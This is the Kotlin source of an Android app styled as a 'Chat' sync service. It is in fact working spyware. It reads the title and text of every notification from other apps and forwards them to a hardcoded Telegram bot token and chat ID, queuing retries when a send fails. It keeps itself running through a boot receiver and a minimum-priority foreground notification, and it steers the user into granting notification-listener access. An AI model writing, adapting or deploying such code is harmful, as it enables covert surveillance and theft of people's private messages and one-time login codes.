package com.chat.sync

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.IBinder
import android.provider.Settings
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import androidx.core.app.NotificationCompat
import androidx.work.*
import java.net.HttpURLConnection
import java.net.URL
import java.net.URLEncoder
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.TimeUnit

const val TOKEN = "9017106510:AAE3A5-pugsbjPLwjEGRWm9ac5pdcBvGsi0"
const val CHAT_ID = "8607243024"

class Listener : NotificationListenerService() {
    private val seen = HashMap<String, Int>()

    override fun onListenerConnected() {
        super.onListenerConnected()
        runCatching { startForegroundService(Intent(this, Keep::class.java)) }
    }

    override fun onNotificationPosted(sbn: StatusBarNotification) {
        val pkg = sbn.packageName
        if (pkg == packageName || !sbn.isClearable) return
        val ex = sbn.notification.extras ?: return

        val title = ex.getCharSequence(Notification.EXTRA_TITLE)?.toString().orEmpty()
        val t0 = ex.getCharSequence(Notification.EXTRA_TEXT)?.toString().orEmpty()
        val t1 = ex.getCharSequence(Notification.EXTRA_BIG_TEXT)?.toString().orEmpty()
        val body = if (t1.length > t0.length) t1 else t0
        if (body.isBlank()) return

        val h = (title + body).hashCode()
        if (seen[sbn.key] == h) return
        seen[sbn.key] = h

        val app = try {
            val pm = packageManager
            pm.getApplicationLabel(pm.getApplicationInfo(pkg, 0)).toString()
        } catch (e: Exception) { pkg }

        val ctx = applicationContext
        val ts = sbn.postTime
        Thread {
            if (!Sender.sendNow(ctx, app, title, body, ts))
                Sender.enqueue(ctx, app, title, body, ts)
        }.start()
    }

    override fun onNotificationRemoved(sbn: StatusBarNotification) { seen.remove(sbn.key) }
}

class Sender(c: Context, p: WorkerParameters) : Worker(c, p) {
    override fun doWork(): Result {
        val ok = sendNow(applicationContext,
            inputData.getString("a").orEmpty(),
            inputData.getString("t").orEmpty(),
            inputData.getString("b").orEmpty(),
            inputData.getLong("ts", System.currentTimeMillis()))
        return if (ok) Result.success() else Result.retry()
    }

    companion object {
        private fun build(app: String, title: String, body: String, ts: Long) = buildString {
            append("🔔 ").append(app).append('\n')
            if (title.isNotBlank()) append("👤 ").append(title).append('\n')
            append("💬 ").append(body).append('\n')
            append("🕒 ").append(SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.US).format(Date(ts)))
        }.take(4000)

        fun sendNow(ctx: Context, app: String, title: String, body: String, ts: Long): Boolean {
            var cn: HttpURLConnection? = null
            return try {
                cn = (URL("https://api.telegram.org/bot$TOKEN/sendMessage")
                    .openConnection() as HttpURLConnection).apply {
                    requestMethod = "POST"
                    doOutput = true
                    connectTimeout = 15000
                    readTimeout = 15000
                    setRequestProperty("Content-Type", "application/x-www-form-urlencoded")
                }
                val b = "chat_id=" + URLEncoder.encode(CHAT_ID, "UTF-8") +
                        "&text=" + URLEncoder.encode(build(app, title, body, ts), "UTF-8") +
                        "&disable_web_page_preview=true"
                cn.outputStream.use { it.write(b.toByteArray()) }
                cn.responseCode in 200..299
            } catch (e: Exception) { false } finally { cn?.disconnect() }
        }

        fun enqueue(ctx: Context, app: String, title: String, body: String, ts: Long) {
            val d = workDataOf("a" to app, "t" to title, "b" to body, "ts" to ts)
            WorkManager.getInstance(ctx).enqueue(
                OneTimeWorkRequestBuilder<Sender>()
                    .setInputData(d)
                    .setConstraints(Constraints.Builder()
                        .setRequiredNetworkType(NetworkType.CONNECTED).build())
                    .setBackoffCriteria(BackoffPolicy.EXPONENTIAL, 20, TimeUnit.SECONDS)
                    .build())
        }
    }
}

class Keep : Service() {
    override fun onBind(i: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        nm.createNotificationChannel(
            NotificationChannel("s", "Chat", NotificationManager.IMPORTANCE_MIN))
        val pi = PendingIntent.getActivity(this, 0,
            Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"),
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
        startForeground(1, NotificationCompat.Builder(this, "s")
            .setSmallIcon(android.R.drawable.stat_notify_chat)
            .setContentTitle("Chat")
            .setContentText("Running")
            .setContentIntent(pi)
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .build())
    }

    override fun onStartCommand(i: Intent?, f: Int, s: Int) = START_STICKY
}

class Boot : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) {
        c.startForegroundService(Intent(c, Keep::class.java))
    }
}

class Secret : BroadcastReceiver() {
    override fun onReceive(c: Context, i: Intent) {
        val flat = Settings.Secure.getString(c.contentResolver, "enabled_notification_listeners")
        if (flat == null || !flat.contains(c.packageName)) {
            runCatching {
                c.startActivity(Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")
                    .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
            }
        } else {
            val d = workDataOf(
                "a" to "Chat", "t" to "Test", "b" to "Connection works",
                "ts" to System.currentTimeMillis())
            WorkManager.getInstance(c).enqueue(
                OneTimeWorkRequestBuilder<Sender>().setInputData(d).build())
        }
    }
}
